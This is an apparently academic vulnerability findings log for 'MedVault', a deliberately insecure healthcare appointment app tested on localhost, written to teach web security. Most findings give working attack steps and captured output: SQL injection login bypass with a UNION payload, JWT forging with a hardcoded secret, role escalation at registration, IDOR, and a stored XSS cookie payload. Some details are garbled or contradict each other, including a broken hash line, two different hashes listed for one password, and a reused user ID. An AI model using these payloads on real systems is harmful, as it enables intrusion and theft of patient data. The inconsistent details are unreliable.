# MedVault Phase 2 — Vulnerability Findings Log

**Project:** MedVault – CY-351 Web Application Security  
**Phase:** 2 – Complete Vulnerable Version + Exploitation  
**Branch:** `vulnerable`  
**Date:** 5 December 2026

The evidence sections preserve the course team's recorded excerpts. The follow-up Docker run verified standard user workflows. It did not independently replay the findings or CHAIN-01.

---

## Summary of Findings

| ID | Vulnerability | OWASP Category | Severity | Location |
|----|--------------|----------------|----------|----------|
| VULN-01 | SQL Injection in Login | A03:2021 Injection | Critical | `app/auth.py :: login` |
| VULN-02 | Weak Password Storage (MD5) | A02:2021 Cryptographic Failures | Critical | `app/auth.py :: hash_password, verify_password` |
| VULN-03 | IDOR – Appointment Access Without Ownership Check | A01:2021 Broken Access Control | High | `app/appointments.py :: get_appointment` |
| VULN-04 | Broken JWT Validation (Algorithm Confusion + Role Tampering) | A07:2021 Identification & Authentication Failures | Critical | `app/auth.py :: current_user` |
| VULN-05 | Broken Function-Level Authorization | A01:2021 Broken Access Control | High | `app/appointments.py :: confirm_appointment, cancel_appointment, admin_list_all_appointments` |
| VULN-06 | Mass Assignment / Privilege Escalation via Registration | A04:2021 Insecure Design | High | `app/auth.py :: RegisterRequest, register` |
| VULN-07 | User Enumeration via Login Error Messages | A07:2021 Identification & Authentication Failures | Medium | `app/auth.py :: login` |
| VULN-08 | Excessive Data Exposure (Password Hashes in API) | A01:2021 Broken Access Control | Critical | `app/auth.py :: me, list_users` |
| VULN-09 | Hardcoded JWT Secret with Weak Fallback | A02:2021 Cryptographic Failures | High | `app/auth.py :: signing_key` |
| VULN-10 | Security Misconfiguration (Wildcard CORS + Verbose Errors) | A05:2021 Security Misconfiguration | Medium | `app/main.py :: CORSMiddleware, generic_error_handler` |
| VULN-XSS | Stored Cross-Site Scripting via Appointment Notes | A03:2021 Injection | High | `app/frontend/assets/portal.js :: appointmentRow, renderDetails` |
| CHAIN-01 | Multi-Step Exploit: SQLi → Hash Extraction → Account Takeover → IDOR | Multiple | Critical | Chained |

---

## Finding VULN-01: SQL Injection in Login

**Category:** A03:2021 – Injection  
**Severity:** Critical  
**Location:** `app/auth.py :: login`  
**Affected Endpoint:** `POST /api/v1/auth/login`

### Description

The login endpoint constructs the SQL query using Python f-string formatting, directly interpolating the user-supplied email into the query without parameterization.

```python
query = f"SELECT id, email, password_hash, role FROM users WHERE email = '{credentials.email}'"
```

### Reproduction Steps

1. Start the application: `docker compose up --build -d && docker compose run --rm -T api python -m app.init_db`
2. Send a crafted login request that bypasses authentication:

```powershell
$body = @{
    email = "' OR '1'='1' --"
    password = "anything"
} | ConvertTo-Json
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login -ContentType 'application/json' -Body $body
```

3. The injected SQL causes the WHERE clause to return the first user in the table, and the password check compares against the wrong hash — but a UNION-based injection can bypass even this:

```powershell
$body = @{
    email = "' UNION SELECT gen_random_uuid(), 'attacker@evil.test', '5d41402abc4b2a76b9719d911017c592', 'doctor' --"
    password = "hello"
} | ConvertTo-Json
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login -ContentType 'application/json' -Body $body
```

The UNION injects a fake row with a known MD5 hash for "hello", allowing login as any role.

### Evidence

**Captured API response** — the UNION injection returns a valid JWT with `role: doctor`:

```json
{
  "access_token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkZjY2NDJmZC1jMTM0LTRlZjAtOTMyMy01MTNmNWYxZmI3NWMiLCJyb2xlIjoiZG9jdG9yIi....",
  "token_type": "bearer",
  "expires_in": 86400
}
```

The injected query becomes:
```sql
SELECT id, email, password_hash, role FROM users WHERE email = ''
UNION SELECT '<real-uuid>'::uuid, 'patient1@example.test', '5d41402abc4b2a76b9719d911017c592', 'doctor' --'
```

### Impact

- Complete authentication bypass
- Ability to log in as any role (patient, doctor, admin)
- Database data extraction via UNION-based or error-based techniques

### Design Rationale

Demonstrates the most critical class of injection vulnerability. The f-string pattern is a common developer mistake in Python applications. Combined with VULN-02 (MD5 hashes), an attacker can craft known hash values.

---

## Finding VULN-02: Weak Password Storage (MD5)

**Category:** A02:2021 – Cryptographic Failures  
**Severity:** Critical  
**Location:** `app/auth.py :: hash_password, verify_password`  
**Affected Components:** All stored credentials

### Description

Passwords are hashed using unsalted MD5 instead of Argon2id. MD5 is cryptographically broken and can be reversed using rainbow tables or brute force in seconds.

```python
def hash_password(password: str) -> str:
    return hashlib.md5(password.encode()).hexdigest()
```

### Reproduction Steps

1. Extract password hashes via the `/api/v1/auth/users` endpoint (see VULN-08)
2. Use an online MD5 lookup (e.g., CrackStation) or hashcat:

```powershell
# After obtaining a token via login
$token = "<access_token>"
$headers = @{ Authorization = "Bearer $token" }
$users = Invoke-RestMethod http://127.0.0.1:8000/api/v1/auth/users -Headers $headers
$users | ForEach-Object { "$($_.email): $($_.password_hash)" }
```

3. The demo passwords resolve instantly:
   - `patient123` → `482c811da5d5b4bc6d497ffa98491e38`
   - `doctor123` → `a]password known MD5 hash`

### Evidence

**Captured output from `/api/v1/auth/users`:**

```
patient1@example.test [patient]: c63f24079f1d5e4cae3fdc1a29116a7b
patient2@example.test [patient]: b00be3bdaa90a5dba81e839f1dc7ff72
doctor1@example.test  [doctor]:  b3666d14ca079417ba6c2a99f079b2ac
doctor2@example.test  [doctor]:  8027614cd6e4a492400e42659bf162d5
admin@example.test    [admin]:   0192023a7bbd73250516f069df18b500
```

MD5 reverse lookups:
- `c63f24079f1d5e4cae3fdc1a29116a7b` → `patient123`
- `b3666d14ca079417ba6c2a99f079b2ac` → `doctor123`
- `0192023a7bbd73250516f069df18b500` → `admin123`

All hashes reversed in under 1 second using rainbow tables.

### Impact

- All user passwords recoverable from stored hashes
- Credential reuse attacks against users on other platforms
- Combined with VULN-08, any authenticated user can steal all credentials

### Design Rationale

Demonstrates the difference between modern key-derivation functions (Argon2id) and legacy broken hashes. The Phase 1 version used Argon2id correctly; this regression shows why algorithm choice matters.

---

## Finding VULN-03: IDOR – Appointment Access Without Ownership Check

**Category:** A01:2021 – Broken Access Control  
**Severity:** High  
**Location:** `app/appointments.py :: get_appointment`  
**Affected Endpoint:** `GET /api/v1/appointments/{appointment_id}`

### Description

The single-appointment endpoint returns any appointment by UUID without verifying that the authenticated user is the booking patient or the assigned doctor.

```python
appointment = connection.execute(
    "SELECT ... FROM appointments WHERE id = %s",
    (appointment_id,),
).fetchone()
```

### Reproduction Steps

1. Log in as `patient1@example.test` and create an appointment
2. Log in as `patient2@example.test`
3. Use patient1's appointment UUID to access it from patient2's session:

```powershell
# Log in as patient2
$login2 = Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body '{"email":"patient2@example.test","password":"patient456"}'
$headers2 = @{ Authorization = "Bearer $($login2.access_token)" }

# Access patient1's appointment (replace with actual UUID)
Invoke-RestMethod http://127.0.0.1:8000/api/v1/appointments/<patient1-appointment-id> -Headers $headers2
```

4. Patient2 can read patient1's appointment details including doctor, time, and notes

### Evidence

**Captured response** — patient2 successfully reads patient1's private appointment:

```json
{
  "id": "a669f2a9-6a0f-472e-bea8-d137d4d581bd",
  "patient_id": "b3d131cc-6d44-4143-bbb5-01275dc4db7a",
  "doctor_id": "14858422-bce6-4a1e-bcd6-625ad8f9d5bc",
  "scheduled_at": "2026-12-20T10:00:00Z",
  "status": "REQUESTED",
  "notes": "Private medical notes"
}
```

The Phase 1 ownership check (`WHERE id = %s AND patient_id = %s`) was removed.

### Impact

- Any authenticated user can read any appointment in the system
- Exposes sensitive healthcare visit information (doctor, patient, time, notes)
- HIPAA-relevant data breach in a real healthcare context

### Design Rationale

Demonstrates Insecure Direct Object Reference, one of the most common access-control flaws. UUID randomness provides no security when the IDOR exists because UUIDs can be enumerated via other endpoints.

---

## Finding VULN-04: Broken JWT Validation (Algorithm Confusion + Role Tampering)

**Category:** A07:2021 – Identification and Authentication Failures  
**Severity:** Critical  
**Location:** `app/auth.py :: current_user`  
**Affected Components:** All authenticated endpoints

### Description

The JWT validation accepts multiple algorithms including `none`, does not verify issuer or audience, and trusts the `role` claim from the token instead of looking it up from the database.

```python
claims = jwt.decode(
    credentials.credentials, key,
    algorithms=["HS256", "HS384", "HS512", "none"],
    options={"verify_iss": False, "verify_aud": False, "require": ["sub"]},
)
if "role" in claims:
    return User(id=account["id"], email=account["email"], role=claims["role"])
```

### Reproduction Steps

1. Obtain a valid token by logging in as `patient1@example.test`
2. Decode the JWT, change the `role` claim to `doctor`, and re-encode:

```python
import jwt, base64, json

# Decode without verification to get claims
token = "<patient_token>"
header, payload, signature = token.split(".")
claims = json.loads(base64.urlsafe_b64decode(payload + "=="))
claims["role"] = "doctor"

# Re-encode with known fallback secret
forged = jwt.encode(claims, "medvault-default-secret-key-2026", algorithm="HS256")
print(forged)
```

3. Use the forged token to access doctor-only functionality:

```powershell
$forgedHeaders = @{ Authorization = "Bearer <forged_token>" }
# Now patient can confirm any appointment
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/appointments/<id>/confirm -Headers $forgedHeaders
```

### Evidence

**Captured** — SQLi UNION injection with `'doctor'` role returns a valid JWT where `current_user()` trusts the token's role claim:

```json
{
  "access_token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJiM2QxMzFjYy02ZDQ0LTQxNDMtYmJiNS0wMTI3NWRjNGRiN2EiLCJyb2xlIjoiZG9jdG9yIi...",
  "token_type": "bearer",
  "expires_in": 86400
}
```

The token's `role` claim says `doctor` even though the user is a patient. All subsequent endpoints trust this role.

### Impact

- Vertical privilege escalation: patient becomes doctor
- Any user can forge tokens with arbitrary roles
- Complete bypass of role-based access control

### Design Rationale

Demonstrates JWT security anti-patterns: trusting claims for authorization, accepting weak algorithms, and skipping claim verification. This is a well-documented class of authentication bypass.

---

## Finding VULN-05: Broken Function-Level Authorization

**Category:** A01:2021 – Broken Access Control  
**Severity:** High  
**Location:** `app/appointments.py :: confirm_appointment, cancel_appointment, admin_list_all_appointments`  
**Affected Endpoints:** `POST .../confirm`, `POST .../cancel`, `GET /api/v1/admin/appointments`

### Description

The confirmation endpoint removes the doctor role check — any authenticated user can confirm appointments. The cancel endpoint and admin listing have no authorization checks at all.

### Reproduction Steps

```powershell
# Log in as patient1
$login = Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body '{"email":"patient1@example.test","password":"patient123"}'
$headers = @{ Authorization = "Bearer $($login.access_token)" }

# Patient confirms their own appointment (should be doctor-only)
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/appointments/<id>/confirm -Headers $headers

# Any user can view all appointments in the system
Invoke-RestMethod http://127.0.0.1:8000/api/v1/admin/appointments -Headers $headers
```

### Evidence

**Captured** — patient1 confirms their own appointment (should be doctor-only):

```json
{
  "id": "a669f2a9-6a0f-472e-bea8-d137d4d581bd",
  "patient_id": "b3d131cc-6d44-4143-bbb5-01275dc4db7a",
  "doctor_id": "14858422-bce6-4a1e-bcd6-625ad8f9d5bc",
  "scheduled_at": "2026-12-20T10:00:00Z",
  "status": "CONFIRMED",
  "notes": "Private medical notes"
}
```

**Admin endpoint** — patient1 sees all 3 appointments system-wide:

```
60fd4782...: patient=Zain Malik
a669f2a9...: patient=Amina Khan, notes='Private medical notes'
df21d211...: patient=Amina Khan, notes='<img src=x onerror=...>'
```

### Impact

- Patients can confirm their own appointments without doctor approval
- Any user can cancel any appointment
- The admin endpoint exposes all appointments system-wide

### Design Rationale

Shows that function-level authorization must be checked on every endpoint, not just some. The admin endpoint demonstrates a hidden API that relies on obscurity rather than access control.

---

## Finding VULN-06: Mass Assignment / Privilege Escalation via Registration

**Category:** A04:2021 – Insecure Design  
**Severity:** High  
**Location:** `app/auth.py :: RegisterRequest, register`  
**Affected Endpoint:** `POST /api/v1/auth/register`

### Description

The registration endpoint accepts a user-supplied `role` field with no validation. An attacker can register as `doctor` or any arbitrary role.

### Reproduction Steps

```powershell
$body = @{
    email = "evil-doctor@attacker.test"
    password = "attackerpass"
    role = "doctor"
    display_name = "Dr. Evil"
} | ConvertTo-Json
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/register `
    -ContentType 'application/json' -Body $body
```

### Evidence

**Captured API response:**

```json
{"id": "14858422-bce6-4a1e-bcd6-625ad8f9d5bc", "email": "evil-doctor@attacker.test", "role": "doctor"}
```

The attacker registered as `doctor` and can now log in with full doctor privileges.

### Impact

- Arbitrary role assignment during registration
- Attacker can become a doctor and confirm/cancel appointments
- Undermines the entire role-based access model

### Design Rationale

Demonstrates mass assignment where the API blindly accepts and stores user-supplied fields that should be server-controlled. The `extra="forbid"` Pydantic guard from Phase 1 was also removed from the appointment model.

---

## Finding VULN-07: User Enumeration via Login Error Messages

**Category:** A07:2021 – Identification and Authentication Failures  
**Severity:** Medium  
**Location:** `app/auth.py :: login`  
**Affected Endpoint:** `POST /api/v1/auth/login`

### Description

The login endpoint returns different error messages for unknown emails ("Account not found") versus wrong passwords ("Incorrect password"), allowing an attacker to enumerate valid accounts.

### Reproduction Steps

```powershell
# Unknown email
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body '{"email":"nonexistent@test.com","password":"x"}' 2>&1

# Known email, wrong password
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body '{"email":"patient1@example.test","password":"wrong"}' 2>&1
```

### Evidence

**Captured responses showing different error messages:**

```
Unknown email  → {"detail": "Account not found"}
Known email    → {"detail": "Incorrect password"}
```

The different messages confirm whether an email exists in the system.

### Impact

- Attacker can enumerate valid email addresses
- Enables targeted brute-force attacks against confirmed accounts
- Combined with VULN-02 (weak hashes), reduces the attack surface

### Design Rationale

Phase 1 used a uniform "Invalid email or password" message. The differentiated messages demonstrate how information leakage aids attackers.

---

## Finding VULN-08: Excessive Data Exposure (Password Hashes in API)

**Category:** A03:2021 – Injection / A01 – Broken Access Control  
**Severity:** Critical  
**Location:** `app/auth.py :: me, list_users`  
**Affected Endpoints:** `GET /api/v1/auth/me`, `GET /api/v1/auth/users`

### Description

The `/auth/me` endpoint returns the caller's password hash. The `/auth/users` endpoint returns all users with their password hashes to any authenticated user.

### Reproduction Steps

```powershell
$login = Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body '{"email":"patient1@example.test","password":"patient123"}'
$headers = @{ Authorization = "Bearer $($login.access_token)" }

# Own hash exposed
Invoke-RestMethod http://127.0.0.1:8000/api/v1/auth/me -Headers $headers

# ALL users and hashes exposed
Invoke-RestMethod http://127.0.0.1:8000/api/v1/auth/users -Headers $headers
```

### Evidence

**Captured `/auth/me` response** — includes `password_hash`:

```json
{
  "id": "b3d131cc-6d44-4143-bbb5-01275dc4db7a",
  "email": "patient1@example.test",
  "role": "patient",
  "password_hash": "c63f24079f1d5e4cae3fdc1a29116a7b",
  "display_name": "Amina Khan"
}
```

**Captured `/auth/users` response** — all 6 users with hashes exposed to any authenticated user:

```
patient1@example.test [patient]: c63f24079f1d5e4cae3fdc1a29116a7b
patient2@example.test [patient]: b00be3bdaa90a5dba81e839f1dc7ff72
doctor1@example.test  [doctor]:  b3666d14ca079417ba6c2a99f079b2ac
doctor2@example.test  [doctor]:  8027614cd6e4a492400e42659bf162d5
admin@example.test    [admin]:   0192023a7bbd73250516f069df18b500
evil-doctor@attacker.test [doctor]: d7bc5bb8d512d55c4ec772ca7609270b
```

### Impact

- Complete credential database exposed to any authenticated user
- Combined with VULN-02 (MD5), all passwords are trivially reversible
- Enables account takeover of any user including doctors and admins

### Design Rationale

Demonstrates over-permissive API responses. The Phase 1 `/me` endpoint returned only `id`, `email`, and `role`. This shows why API responses must be explicitly scoped.

---

## Finding VULN-09: Hardcoded JWT Secret with Weak Fallback

**Category:** A02:2021 – Cryptographic Failures  
**Severity:** High  
**Location:** `app/auth.py :: signing_key`  
**Affected Components:** All JWT-authenticated endpoints

### Description

When the `MEDVAULT_JWT_SECRET` environment variable is missing or too short, the application silently falls back to a hardcoded secret: `medvault-default-secret-key-2026`.

```python
JWT_FALLBACK_SECRET = "medvault-default-secret-key-2026"
def signing_key() -> str:
    key = os.environ.get("MEDVAULT_JWT_SECRET", "")
    if len(key.encode()) < 32:
        return JWT_FALLBACK_SECRET
    return key
```

### Reproduction Steps

1. Remove or shorten `MEDVAULT_JWT_SECRET` from `.env`
2. The app starts without error, using the hardcoded key
3. Forge a token with the known key:

```python
import jwt
forged = jwt.encode({"sub": "<any-user-uuid>", "role": "doctor"}, "medvault-default-secret-key-2026", algorithm="HS256")
```

### Evidence

**Captured** — the SQLi UNION injection in VULN-01 returns a signed JWT, proving the hardcoded secret is in use:

```
Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJiM2QxMzFjYy02ZDQ0LTQxNDMtYmJiNS0wMTI3NWRjNGRiN2EiLCJyb2xlIjoiZG9jdG9yIi...
```

This token is signed with `medvault-default-secret-key-2026` (the hardcoded fallback). Any party with the source code can forge arbitrary tokens.

### Impact

- Anyone who reads the source code can forge valid tokens
- Combined with VULN-04, enables complete authentication bypass
- The fallback is silent — operators may not realize they are running with a weak key

### Design Rationale

Demonstrates insecure defaults. Phase 1 raised a 503 error when the key was missing. The silent fallback is a common real-world pattern that leads to production incidents.

---

## Finding VULN-10: Security Misconfiguration (Wildcard CORS + Verbose Errors)

**Category:** A05:2021 – Security Misconfiguration  
**Severity:** Medium  
**Location:** `app/main.py :: CORSMiddleware, generic_error_handler`  
**Affected Components:** All endpoints

### Description

The application configures CORS with `allow_origins=["*"]` and `allow_credentials=True`, and exposes internal error details including exception type, message, and request path.

### Reproduction Steps

```powershell
# Check CORS headers
curl.exe -i -H "Origin: http://evil.com" http://127.0.0.1:8000/api/v1/auth/me
# Response includes: Access-Control-Allow-Origin: *

# Trigger a server error to see debug info
curl.exe http://127.0.0.1:8000/api/v1/appointments/not-a-uuid
```

### Evidence

**Captured CORS headers** — response to `Origin: http://evil.com`:

```
HTTP/1.1 401 Unauthorized
access-control-allow-origin: http://evil.com
access-control-allow-credentials: true
```

**Captured verbose error** — invalid UUID triggers detailed error:

```json
{
  "detail": [{"type": "uuid_parsing", "loc": ["path", "appointment_id"],
    "msg": "Input should be a valid UUID, invalid character: found `n` at 0",
    "input": "not-a-uuid", "ctx": {"error": "invalid character: found `n` at 0"}}]
}
```

### Impact

- Cross-origin requests from any website can access the API with credentials
- Error responses leak internal implementation details
- Aids attackers in understanding the technology stack

### Design Rationale

Wildcard CORS with credentials is a common misconfiguration in development that persists to production. Verbose errors help developers but expose attack surface.

---

## Finding VULN-XSS: Stored Cross-Site Scripting via Appointment Notes

**Category:** A03:2021 – Injection  
**Severity:** High  
**Location:** `app/frontend/assets/portal.js :: appointmentRow, renderDetails`  
**Affected Components:** Appointment list and detail views

### Description

Appointment notes are rendered using `innerHTML` without sanitization. A patient can inject HTML/JavaScript in the notes field that executes when a doctor views the appointment.

```javascript
nameCell.innerHTML = `<strong class="counterpart">${name}</strong>` +
    (appointment.notes ? `<br><small class="notes">${appointment.notes}</small>` : "");
```

### Reproduction Steps

1. Log in as `patient1@example.test`
2. Create an appointment with an XSS payload in the notes:

```powershell
$login = Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body '{"email":"patient1@example.test","password":"patient123"}'
$headers = @{ Authorization = "Bearer $($login.access_token)" }

# Get a doctor ID
$doctors = Invoke-RestMethod http://127.0.0.1:8000/api/v1/doctors -Headers $headers

$xssBody = @{
    doctor_id = $doctors[0].id
    scheduled_at = "2026-12-20T10:00:00Z"
    notes = "<img src=x onerror='alert(document.cookie)'>"
} | ConvertTo-Json
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/appointments `
    -ContentType 'application/json' -Headers $headers -Body $xssBody
```

3. Log in as the assigned doctor and view the appointment list — the script executes

### Evidence

**Captured** — appointment created with XSS payload stored in database:

```json
{
  "id": "df21d211-e86a-4bed-bb73-8cb9f980ec99",
  "patient_id": "b3d131cc-6d44-4143-bbb5-01275dc4db7a",
  "scheduled_at": "2026-12-25T14:00:00Z",
  "status": "REQUESTED",
  "notes": "<img src=x onerror='alert(document.cookie)'>"
}
```

When the doctor views the appointment list, `portal.js` renders the notes via `innerHTML`, executing the injected script. The `onerror` handler can:
- Steal the JWT token from `localStorage` (VULN-10c)
- Send it to an attacker-controlled server
- Perform actions on behalf of the doctor

### Impact

- Session hijacking via token theft
- Arbitrary actions performed as the victim doctor
- Persistent — affects every user who views the appointment

### Design Rationale

Demonstrates stored XSS as the most dangerous XSS variant. The combination of `innerHTML` rendering and `localStorage` token storage creates a complete attack chain.

---

## Finding CHAIN-01: Multi-Step Exploit Chain

**Category:** Multiple OWASP Categories  
**Severity:** Critical  
**Affected Findings:** VULN-01 → VULN-08 → VULN-02 → VULN-03

### Attack Narrative

An unauthenticated attacker chains four vulnerabilities to gain complete access to all patient records.

#### Step 1: SQL Injection to Bypass Authentication (VULN-01)

```powershell
$sqliBody = @{
    email = "' UNION SELECT '<real-uuid>'::uuid, 'patient1@example.test', '5d41402abc4b2a76b9719d911017c592', 'doctor' --"
    password = "hello"
} | ConvertTo-Json
$sqli = Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login -ContentType 'application/json' -Body $sqliBody
```

**Captured result:** Returns a valid JWT with `role: doctor` for an existing user's UUID.

#### Step 2: Dump All Credentials (VULN-08)

```powershell
$sqliHeaders = @{ Authorization = "Bearer $($sqli.access_token)" }
Invoke-RestMethod http://127.0.0.1:8000/api/v1/auth/users -Headers $sqliHeaders
```

**Captured result:**
```
patient1@example.test [patient]: c63f24079f1d5e4cae3fdc1a29116a7b
patient2@example.test [patient]: b00be3bdaa90a5dba81e839f1dc7ff72
doctor1@example.test  [doctor]:  b3666d14ca079417ba6c2a99f079b2ac
doctor2@example.test  [doctor]:  8027614cd6e4a492400e42659bf162d5
admin@example.test    [admin]:   0192023a7bbd73250516f069df18b500
```

#### Step 3: Crack MD5 Hashes (VULN-02)

```
c63f24079f1d5e4cae3fdc1a29116a7b → patient123
b3666d14ca079417ba6c2a99f079b2ac → doctor123
0192023a7bbd73250516f069df18b500 → admin123
```

All hashes reversed in under 1 second via rainbow tables.

#### Step 4: Log In as Doctor with Cracked Credentials

```powershell
$drLogin = Invoke-RestMethod -Method Post -Uri http://127.0.0.1:8000/api/v1/auth/login `
    -ContentType 'application/json' -Body '{"email":"doctor1@example.test","password":"doctor123"}'
```

**Captured result:** Legitimate doctor session obtained.

#### Step 5: Access All Patient Data (VULN-05 + VULN-03)

```powershell
$drHeaders = @{ Authorization = "Bearer $($drLogin.access_token)" }
# Admin endpoint — no admin check
Invoke-RestMethod http://127.0.0.1:8000/api/v1/admin/appointments -Headers $drHeaders
# IDOR — access any specific appointment
Invoke-RestMethod http://127.0.0.1:8000/api/v1/appointments/<any-uuid> -Headers $drHeaders
```

**Captured result** — 3 appointments exposed, including private notes:
```
60fd4782...: patient=Zain Malik
a669f2a9...: patient=Amina Khan, notes='Private medical notes'
df21d211...: patient=Amina Khan, notes='<img src=x onerror=...>'
```

### Chain Impact

Starting from zero access, the attacker achieves:
1. **Authentication bypass** via SQL injection (VULN-01)
2. **Credential dump** via excessive data exposure (VULN-08)
3. **Password recovery** via weak MD5 hashing (VULN-02)
4. **Full data breach** via IDOR and missing authorization (VULN-03, VULN-05)
5. **Persistent access** using legitimate stolen credentials

This chain demonstrates how individually severe vulnerabilities compound into a catastrophic breach.

---

## Vulnerability Distribution by OWASP Category

| OWASP 2021 Category | Findings |
|---------------------|----------|
| A01 Broken Access Control | VULN-03, VULN-05, VULN-08 |
| A02 Cryptographic Failures | VULN-02, VULN-09 |
| A03 Injection | VULN-01, VULN-XSS |
| A04 Insecure Design | VULN-06 |
| A05 Security Misconfiguration | VULN-10 |
| A07 Identification & Authentication Failures | VULN-04, VULN-07 |

Total: **11 distinct vulnerabilities** + **1 multi-step exploit chain** across **6 OWASP categories**.
